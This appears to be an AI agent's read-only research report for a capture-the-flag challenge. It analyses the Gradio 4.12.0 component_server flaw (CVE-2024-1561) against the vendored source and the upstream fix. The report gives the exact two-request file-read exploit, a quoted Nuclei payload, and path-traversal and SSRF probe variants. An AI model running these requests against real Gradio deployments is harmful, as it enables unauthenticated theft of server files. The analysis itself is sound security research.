# research

STATUS: OK

Lane: research (read-only). No remote instance calls (`ycc.py start/stop` never invoked), no docker
commands run. All target-specific claims are derived from the vendored `work/src/gradio` (the
unmodified 4.12.0 sdist installed by the Dockerfile) plus upstream advisories/PoCs, and are
cross-checked against the coordinator's already-verified 11:2x evidence.

---

## 0. CVE ID CORRECTION (read this first — the task brief had them swapped)

The task described "CVE-2024-4941 (/component_server move_resource_to_block_cache)" and
"CVE-2024-1561 (path traversal in /file=)". Both labels are wrong. Correct mapping:

| CVE | GHSA | Real mechanism | Affected | Fixed |
|---|---|---|---|---|
| **CVE-2024-1561** | GHSA-G9CJ-CFPP-4G2X | `/component_server` invokes **any** attribute of a Block/Component with attacker `fn_name`; `move_resource_to_block_cache()` copies any readable file into the cache, then `/file=` serves it | `< 4.13.0` | **4.13.0** (PR #6884, commit `24a5836`) |
| **CVE-2024-4941** | GHSA-6v6g-j5fq-hpvw | `json_component.py` `postprocess()` `json.loads`es a user string; a `{"path": ...}` key triggers a file move (JSON-component LFI) | `< 4.31.3` | 4.31.3 |
| **CVE-2024-1728** | GHSA-m842-4qm8-7gpq (dup: GHSA-3f95-mxq2-2f63, withdrawn) | UploadButton file-path validation / `/queue/join` LFI | `< 4.19.2` | 4.19.2 |
| CVE-2023-51449 | GHSA-6qm2-wpxq-7qh2 | `/file=` path traversal + SSRF | `< 4.11.0` | **4.11.0** (PR #6833, commit `1b9d423`) |

Consequences for this challenge:
- The working chain in BRIEF is **CVE-2024-1561**, not CVE-2024-4941.
- **GHSA-3f95-mxq2-2f63 is a withdrawn duplicate of CVE-2024-1728** (patched 4.19.2). It is *not*
  the `/file=` advisory and it is not the component_server advisory. Citing it as the
  component_server advisory would be an attribution error in the writeup.
- **CVE-2024-4941 does not apply to 4.12.0 at all** — see §4/R8. At 4.12.0,
  `json_component.py:72-78` `postprocess()` is `json.loads` only, with no `path`-key file move
  (that code was introduced around 4.25 and fixed in 4.31.3). Even if it did exist, this app has
  no JSON component.

---

## 1. (a) Exact 4.12.0 route signatures (vendored `work/src/gradio/routes.py`)

All file/API routes carry `dependencies=[Depends(login_check)]`; `login_check` is a no-op when
`app.auth is None` (routes.py:224-229), which is the case for this app — so **everything below is
unauthenticated**.

| Route (exact) | Line | Body / query model | Notes |
|---|---|---|---|
| `HEAD,GET /file={path_or_url:path}` | 431-432 | path param | the route prefix is literally `/file=` (no slash); `:path` captures the remainder, so `/file=/flag` → `path_or_url="/flag"` |
| `GET /file/{path:path}` (deprecated) | 520 | path param | delegates to the same `file()` handler |
| `GET /static/{path:path}` | 371 | path param | **no** `login_check`, `safe_join(STATIC_PATH_LIB, path)` |
| `GET /assets/{path:path}` | 402 | path param | `safe_join(BUILD_PATH_LIB, path)` |
| `GET /custom_component/{id}/{type}/{file_name}` | 376 | path params | `safe_join(<component module dir>, ...)`; 404 if no custom component |
| `HEAD,GET /proxy={url_path:path}` | 415-416 | path param | requires `is_http_url_like`; SSRF surface only, not file read |
| `POST /run/{api_name}`, `/run/{api_name}/`, `/api/{api_name}`, `/api/{api_name}/` | 536-539 | `PredictBody` | there is **no literal `/run/predict` route**; `/run/predict` resolves because `api_name="predict"` is the default for a `gr.Interface` endpoint |
| `POST /queue/join` | 667 | `PredictBody` | returns `{"event_id": ...}`; 503 if queue stopped, 400 on rejection |
| `GET /queue/data?session_hash=` | 582 | query param | SSE stream |
| `GET /queue/status` | 705 | — | queue estimation |
| `POST /component_server`, `POST /component_server/` | 692-693 | `ComponentServerBody` | **the vuln** |
| `POST /upload` | 758 | multipart (`files`) | writes to `uploaded_file_dir/<sha1>/<basename>` |
| `GET /upload_progress?upload_id=` | 713 | query param | SSE |
| `GET /config`, `GET /info`, `GET /`, `/theme.css`, `/robots.txt`, `/startup-events`, `/user`, `/app_id`, `/token`, `GET /login_check`, `GET /dev/reload`, `POST /reset` | various | — | `/config` is the unauthenticated recon endpoint (component ids, `allowed_paths`, api names) |

Request models (data_classes.py):

```python
# data_classes.py:87-91
class ComponentServerBody(BaseModel):
    session_hash: str
    component_id: int
    fn_name: str
    data: Any

# data_classes.py:65-80
class PredictBody(BaseModel):
    session_hash: Optional[str] = None
    event_id: Optional[str] = None
    data: List[Any]
    event_data: Optional[Any] = None
    fn_index: Optional[int] = None
    trigger_id: Optional[int] = None
    batched: Optional[bool] = False
    request: Optional[Request] = None
```

`session_hash` need not be pre-existing: `app.state_holder[body.session_hash]` hits
`StateHolder.__getitem__` (state_holder.py), which **auto-creates** a `SessionState` for any
string. So an arbitrary constant such as `"aaaaaaaaaaa"` is valid. Because the fresh
`SessionState._data` is empty, `component_id in state` is False and the handler falls through to
`app.get_blocks().blocks[component_id]` — i.e. the global block registry.

---

## 2. (b) Is `fn_name` allowlisted in 4.12.0? **NO.**

```python
# routes.py:692-703  (gradio 4.12.0 — vendored, verbatim)
@app.post("/component_server", dependencies=[Depends(login_check)])
@app.post("/component_server/", dependencies=[Depends(login_check)])
def component_server(body: ComponentServerBody):
    state = app.state_holder[body.session_hash]
    component_id = body.component_id
    block: Block
    if component_id in state:
        block = state[component_id]
    else:
        block = app.get_blocks().blocks[component_id]
    fn = getattr(block, body.fn_name)
    return fn(body.data)
```

No allowlist, no `hasattr` guard, no type check, no `_is_server_fn` check. `getattr` is called with
the raw attacker string and the resulting callable is invoked with `body.data` as the sole
positional argument.

The fix landed in **4.13.0** and is an *attribute-marker* allowlist (not a name list):

```python
# routes.py:692-708  (gradio 4.13.0, upstream raw) — the diff
-            fn = getattr(block, body.fn_name)
-            return fn(body.data)
+            fn = getattr(block, body.fn_name, None)
+            if fn is None or not getattr(fn, "_is_server_fn", False):
+                raise HTTPException(
+                    status_code=status.HTTP_404_NOT_FOUND,
+                    detail="Function not found.",
+                )
+            return fn(body.data)
```

Important subtlety: the marker machinery **already exists in 4.12.0 but is never enforced by
routes.py**. `components/base.py:123-125` defines `def server(fn): fn._is_server_fn = True`, and
`components/base.py:151-155` builds `self.server_fns` from `self.__class__.__dict__.values()`.
Two consequences:
1. `server_fns` is built from the component's **own** class `__dict__`, so inherited `Block`
   methods are *never* in it. `move_resource_to_block_cache` is defined on `Block`
   (blocks.py:237) and is undecorated → it is **not** a legit server fn, which is exactly why the
   4.13.0 check kills it.
2. In 4.12.0 only **one** method in the whole tree is `@server`-decorated:
   `FileExplorer.ls` (`components/file_explorer.py`). So 4.13.0's effective allowlist is a single
   method, and 4.12.0's effective allowlist is "everything".

Failure mode for a bad name: `AttributeError` with no handler → **500** (not 404), which is a
useful oracle for probing whether a method exists.

---

## 3. (c) Is `/file=` `../` traversal still open in 4.12.0? **NO — fixed in 4.11.0.**

```python
# routes.py:433-466 (4.12.0)
abs_path = utils.abspath(path_or_url)
in_blocklist = any(utils.is_in_or_equal(abs_path, bp) for bp in blocks.blocked_paths)
is_dir = abs_path.is_dir()
if in_blocklist or is_dir:
    raise HTTPException(403, f"File not allowed: {path_or_url}.")
created_by_app = str(abs_path) in set().union(*blocks.temp_file_sets)
in_allowlist = any(utils.is_in_or_equal(abs_path, ap) for ap in blocks.allowed_paths)
was_uploaded = utils.is_in_or_equal(abs_path, app.uploaded_file_dir)
is_cached_example = utils.is_in_or_equal(abs_path, utils.abspath(utils.get_cache_folder()))
if not (created_by_app or in_allowlist or was_uploaded or is_cached_example):
    raise HTTPException(403, f"File not allowed: {path_or_url}.")
```

The traversal defence is inside `is_in_or_equal` (utils.py:925-939):

```python
path_1, path_2 = abspath(path_1), abspath(path_2)
try:
    if ".." in str(path_1.relative_to(path_2)):  # prevent path traversal
        return False
except ValueError:
    return False
return True
```

Why this closes the CVE-2023-51449 hole: `utils.abspath` (utils.py:907-921) deliberately does
**not** normalise `..` for absolute inputs (`if path.is_absolute(): return path`). The pre-4.11.0
bug was `str(path_1).startswith("..")`-style checking, which missed mid-path traversal. The
current check uses `Path.relative_to`, which is *lexical*, so `Path("/tmp/gradio/../../flag")
.relative_to("/tmp/gradio")` yields `"../../flag"` → contains `".."` → `False`. Mid-path traversal
is therefore caught, and `--path-as-is` / `%2e%2e%2f` variants all decode to a literal `..`
segment and are caught too. Corroboration: advisory GHSA-6qm2-wpxq-7qh2 ("Make the `/file` secure
against file traversal attacks and SSRF", patched **4.11.0**) and 4.11.0 changelog entry
PR #6833 "Prevent file traversals" (commit `1b9d423`). 4.12.0's changelog contains no security fix
for `/file`, i.e. 4.12.0 ships the 4.11.0 fix.

**Static routes are also closed.** `safe_join` is gradio-local (routes.py:844-867), a werkzeug
port: it `posixpath.normpath`s the input, then 403s on `os.path.isabs`, `filename == ".."`,
`filename.startswith("../")`, Windows alt-seps, and on directories; 404 if not present. `/static`
and `/assets` are additionally confined to `site-packages/gradio/templates/frontend/{static,}` —
no sensitive files. `/static` has no `login_check` but that buys nothing.

### The one non-obvious thing `/file=` *does* give you (this is the enabler, not a bug)

`was_uploaded = is_in_or_equal(abs_path, app.uploaded_file_dir)` and
`uploaded_file_dir = os.environ.get("GRADIO_TEMP_DIR") or str((Path(tempfile.gettempdir())/"gradio").resolve())`
(routes.py:142-144) — i.e. **`/tmp/gradio`**, which is the same path as
`Block.GRADIO_CACHE` (blocks.py:123-128). Therefore:

> **Anything that lands anywhere under `/tmp/gradio` is servable via `/file=` regardless of
> `temp_files` registration.**

So the `temp_files` bookkeeping in `move_resource_to_block_cache` is *not* load-bearing for
exploitation — landing the copy in `/tmp/gradio/<sha1(content)>/` is sufficient. This is why the
chain is robust and why a failed/skipped `temp_files.add()` would still work.
(Note `get_cache_folder()` is a *relative* default `gradio_cached_examples`, so the
`is_cached_example` branch points at `<cwd>/gradio_cached_examples`, not at `/tmp/gradio`.)

---

## 4. (d) Which `fn_name` reads arbitrary files on THIS app?

The app is `gr.Interface(fn=echo, inputs="text", outputs="text")` — the only components are two
`gr.Textbox`. Block registry ids come from `/config` (BRIEF: `components[0].id == 3`); because
`BlockContext(Block)` (blocks.py:268) and layout blocks are in the same registry, *any* valid id
works, and the id does not have to be a Textbox.

`read_from_cache` and `save_flagged` **do not exist in 4.12.0** (grep of the whole tree: zero
hits). `save_flagged` lives on `FlaggingCallback` subclasses in `flagging.py`, never on `Block`/
`Component`, so it is unreachable via `getattr(block, ...)`. `read_from_flag` exists
(components/base.py:96, 269; json_component.py:89) but only `json.loads`es a payload — no file
access.

Callable surface actually reachable on a Textbox (Block + Component public methods):
`move_resource_to_block_cache`, `get_config`, `constructor_args`, `recover_kwargs`, `events`,
`render`, `unrender`, `get_block_name`, `get_expected_parent`, `as_example`, `api_info`,
`preprocess`, `postprocess`, `example_inputs`, `flag`, `read_from_flag`, plus every dunder.

Verdict per candidate:

| `fn_name` | One-shot arbitrary file read? | Why |
|---|---|---|
| **`move_resource_to_block_cache`** | **YES (the primitive)** | blocks.py:237-265: `abspath`s the arg, and if it is not already under `GRADIO_CACHE` calls `save_file_to_cache` → `shutil.copy2` into `/tmp/gradio/<sha1(content)>/<basename>`; returns the path. Then `/file=` serves it. Two requests. |
| `postprocess` | No | Textbox.postprocess (components/textbox.py:123) is `str(value)`. `File.postprocess` (components/file.py:152) only wraps `FileData` + `Path(file).stat()` — a stat, not a read. No `postprocess` in 4.12.0 calls `move_resource_to_block_cache`. |
| `preprocess` | No | Textbox returns the payload unchanged. |
| `as_example` | **No on Textbox — but yes on Image/Video** | `Component.as_example` (components/base.py:244-246) returns `input_data` verbatim, and Textbox does not override it. **However `Image.as_example` (components/image.py:205-208) and `Video.as_example` (components/video.py:343-346) *do* `return self.move_resource_to_block_cache(input_data)`** — so on an app containing an Image or Video component, `fn_name="as_example"` is a second alias for the same primitive. This app has neither, so it is a dead end *here*. |
| `read_from_flag` | No | `json.loads`/`data_model.from_json` only. |
| `read_from_cache` | n/a | does not exist in 4.12.0. |
| `save_flagged` | n/a | not a Block/Component method in 4.12.0. |
| `__getattribute__` / `get_config` / `recover_kwargs` | No | introspection/recon only (e.g. `fn_name="__getattribute__", data="GRADIO_CACHE"` returns `"/tmp/gradio"`). |

**Answer: `move_resource_to_block_cache` is the only arbitrary-file-read `fn_name` on this
deployment, and it does not need `temp_files` registration to work** (see the `/tmp/gradio`
allowlist above). No single-request read exists on a Textbox-only app in 4.12.0. Note the
`as_example` caveat above: it is a *synonym* for the same primitive on `gr.Image`/`gr.Video`, so it
must not be dismissed as harmless in the general case — only for this app.

---

## 5. Ranked table of request variants (for this exact deployment)

`COMP = <a component id from GET /config>` (BRIEF: 3 works; any registry id, including layout
blocks, also works). All requests unauthenticated. `S = "aaaaaaaaaaa"`.

| # | Variant | Request | Predicted result | Confidence |
|---|---|---|---|---|
| **1** | **CVE-2024-1561, two-step** | `POST /component_server` `{"session_hash":"S","component_id":COMP,"fn_name":"move_resource_to_block_cache","data":"/flag"}` → `GET /file=<returned path>` | 200, body = the cache path `/tmp/gradio/<sha1>/flag`; then 200 + raw `/flag` bytes | **VERIFIED** (coordinator 11:2x, LOCAL-ONLY flag) |
| 2 | Same on a different `COMP` | as #1 with another id from `/config` | identical — `BlockContext`/`Blocks` also inherit `Block` | high; pure fallback if an id is session-shadowed |
| 3 | Same, `data` as `"/flag"` vs `"/flag/"` vs `"/./flag"` | as #1 | identical (all `abspath` to a non-cache path; `Path(...).name == "flag"`) | high; cosmetic only |
| 4 | Skip step 2 via `/file/` deprecated form | `GET /file/tmp/gradio/<sha1>/flag` | 200, same bytes (routes.py:520 delegates) | high; useful if a proxy mangles `/file=` |
| 5 | `data` = `"file:///flag"` | as #1 | `is_http_url_like` false → treated as a literal path → `FileNotFoundError` → 500 | medium; **do not bother** |
| 6 | `data` = `"http://127.0.0.1:7860/config"` | as #1 | `save_url_to_cache` fetches it (SSRF flavour) — not `/flag` | low value |
| 7 | `/file=` traversal | `GET /file=/../flag`, `GET /file=/tmp/gradio/../../flag`, `--path-as-is`, `%2e%2e%2f` | **403** — closed since 4.11.0 (§3) | **dead end** |
| 8 | `/file=/flag` | `GET /file=/flag` | **403 `File not allowed: /flag`** — outside `/tmp/gradio`, no allowlist | **dead end** (matches BRIEF negative control) |
| 9 | `/static` traversal | `GET /static/../../../etc/passwd` | **403** (`safe_join` rejects `../`), and the base dir holds no secrets | **dead end** |
| 10 | `/queue/join` / `/run/predict` LFI (CVE-2024-1728 family) | `POST /queue/join` `{"data":["/flag"],"fn_index":0,"session_hash":"S"}` | echo returns the *string* `"/flag"`; no upload component, no path handling → no read | **dead end** |
| 11 | `postprocess`/`preprocess`/`as_example`/`read_from_flag` | `fn_name` = one of those, `data="/flag"` | returns `"/flag"` or `str` thereof; no filesystem touch on a **Textbox** (see §4: `as_example` *would* read on an Image/Video component) | **dead end on this app** |
| 12 | JSON-component LFI (CVE-2024-4941) | `fn_name="postprocess"` on a JSON component with `data='{"path":"/flag"}'` | **not applicable**: 4.12.0 `json_component.postprocess` has no `path` handling, and this app has no JSON component | **dead end, twice** |
| 13 | `fn_name="__init__"` / `"__setattr__"` / `"__class__"` | as #1 | re-init / TypeError / non-serialisable → 500 | dead end (recon only) |

**Recommended path for the coordinator:** variant #1 unchanged. It is the shortest chain, matches
public PoCs byte-for-byte, and is already verified. Variants #2-#4 are the only meaningful
fallbacks; #7-#13 are confirmed dead ends and should not be spent on.

### Reference payloads (public PoC parity)

Nuclei template `CVE-2024-1561.yaml` (nvn1729 / DiabloHTB) — identical shape to variant #1:

```
POST /component_server HTTP/1.1
Content-Type: application/json

{"component_id": "1", "data": "{{path}}", "fn_name": "move_resource_to_block_cache", "session_hash": "aaaaaaaaaaa"}
```
then `GET /file={{download_path}}`. The template's own `name` field is
`"Gradio 4.3-4.12 - Local File Read"`, and DiabloHTB's README states verbatim:
*"Affected Version: Gradio 4.12.0 … fixed in PR #6884 and was released in version 4.13.0."*

Two cosmetic differences from the template that do **not** matter: the template uses
`component_id: "1"` as a JSON *string* (pydantic coerces to `int`), and this app's ids start at 3.

---

## 6. Root-cause chain, restated precisely (for the writeup)

1. `POST /component_server` — `ComponentServerBody` accepts attacker `session_hash`,
   `component_id`, `fn_name`, `data` (data_classes.py:87-91).
2. `state_holder[session_hash]` auto-creates a session for any string, so no prior interaction is
   needed (state_holder.py).
3. `block = app.get_blocks().blocks[component_id]` — any registry id, no ownership check
   (routes.py:698-701).
4. `fn = getattr(block, body.fn_name); return fn(body.data)` — **no allowlist** (routes.py:702-703).
   *This is the missing `_is_server_fn` check that 4.13.0 adds.*
5. `Block.move_resource_to_block_cache("/flag")` — `abspath`s the path, sees it is outside
   `GRADIO_CACHE` (`/tmp/gradio`), and `shutil.copy2`s it to
   `/tmp/gradio/<sha1(file contents)>/flag` (blocks.py:237-265 → processing_utils.py:167-180).
6. `GET /file=/tmp/gradio/<sha1>/flag` — passes because the path is under `uploaded_file_dir`
   `/tmp/gradio` (and separately because it is in the block's `temp_files`), and `blocked_paths` is
   empty (routes.py:433-466). File read.

Privilege requirement: the copy is made by the gradio process, which in the challenge image is uid
10001 — the owner of `/flag` (mode 0400). `shutil.copy2` therefore succeeds and the copy is served
by the same uid.

---

## 7. Sources

- **Kept — primary / decisive:**
  - Vendored 4.12.0 source, `work/src/gradio/{routes.py, blocks.py, utils.py, state_holder.py,
    data_classes.py, processing_utils.py, components/base.py, components/textbox.py,
    components/json_component.py}` — authoritative for every line cited above.
  - gradio 4.13.0 `routes.py` (raw upstream) — the exact security diff proving the 4.12.0 absence
    of an allowlist.
  - gradio 4.13.0 `CHANGELOG.md` — PR #6884 `24a5836` "Component Server fix"; 4.11.0 PR #6833
    `1b9d423` "Prevent file traversals".
  - GHSA-G9CJ-CFPP-4G2X / CVE-2024-1561 advisory — `< 4.13.0`, patched 4.13.0, "invocation of any
    method on a `Component` class … `move_resource_to_block_cache()`".
  - GHSA-6qm2-wpxq-7qh2 / CVE-2023-51449 — `/file` traversal + SSRF, patched **4.11.0**.
  - GHSA-6v6g-j5fq-hpvw / CVE-2024-4941 — JSON component `postprocess`, `< 4.31.3`.
  - GHSA-m842-4qm8-7gpq / CVE-2024-1728, and GHSA-3f95-mxq2-2f63 — the latter is a **withdrawn
    duplicate** of the former.
  - `projectdiscovery/nuclei-templates` `http/cves/2024/CVE-2024-1561.yaml` — reference payload.
  - `DiabloHTB/CVE-2024-1561` README — states "Affected Version: Gradio 4.12.0".
- **Dropped:**
  - `huntr.com/bounties/4acf584e-…` — fetch aborted twice; content is fully superseded by the
    advisory text and the source.
  - `horizon3.ai/attack-research/.../gradio` — URL now serves an unrelated ServiceNow press
    release; no usable content.
  - `github.com/advisories/GHSA-G9CJ-CFPP-4G2X` HTML page — fetch aborted; advisory text obtained
    via search snippet + OSV/NVD mirror.
  - `exploit-intel.com`, `poc.biu.life`, `sploitus.com`, `blog.certcube.com` — SEO/aggregator
    restatements of the same advisory; one (sploitus) is quoted only for the "4.12.0, fixed in
    4.13.0" corroboration.
  - `e-com-net.com` 玄机靶场 writeup — same CVE, but it is a lab walkthrough with a fake flag;
    nothing beyond variant #1.

---

## 8. Gaps / residual risk

- **Not empirically re-verified by me.** Per the brief I made no requests to `0.0.0.0:7860` and no
  docker calls; variant #1's 200s are the coordinator's 11:2x evidence, and everything else in §5
  is a static prediction. Variants #5-#13 are *predicted* 403/500/dead-end, not observed.
- **`component_id` enumeration is unverified.** BRIEF fixes `components[0].id == 3`; I did not read
  `/config`, so I cannot say which ids are layout blocks vs Textboxes. §5 row 2 rests on
  `BlockContext(Block)` inheritance, not on an observed `/config`.
- **Symlink residual (theoretical, unexploited).** `utils.abspath` explicitly does not resolve
  symlinks, and `is_in_or_equal` is lexical, so a symlink placed *inside* `/tmp/gradio` pointing at
  `/flag` would pass the `/file=` gate and be served. I found no reachable primitive that makes the
  app create such a symlink (`/upload` uses `Path(filename).name` and writes regular files; nothing
  in `component_server` symlinks). Recorded as a hardening note, not a route.
- **If the real instance differs** (e.g. `GRADIO_TEMP_DIR` set, or a proxy that normalises paths
  before Starlette sees them), re-check `/config` for `allowed_paths`/`root_path` and re-derive
  `uploaded_file_dir` before trusting §3's `/tmp/gradio` reasoning.

## 9. NEXT

Re-run variant #1 against the remote instance exactly as-is (`component_server` →
`move_resource_to_block_cache` → `/file=<path>`), with `component_id` taken from the live
`/config` rather than hardcoded, and submit the returned bytes. Do not spend requests on `/file=`
or `/static` traversal — both are closed at 4.12.0. When writing up, label the bug
**CVE-2024-1561 / GHSA-G9CJ-CFPP-4G2X**, not CVE-2024-4941.
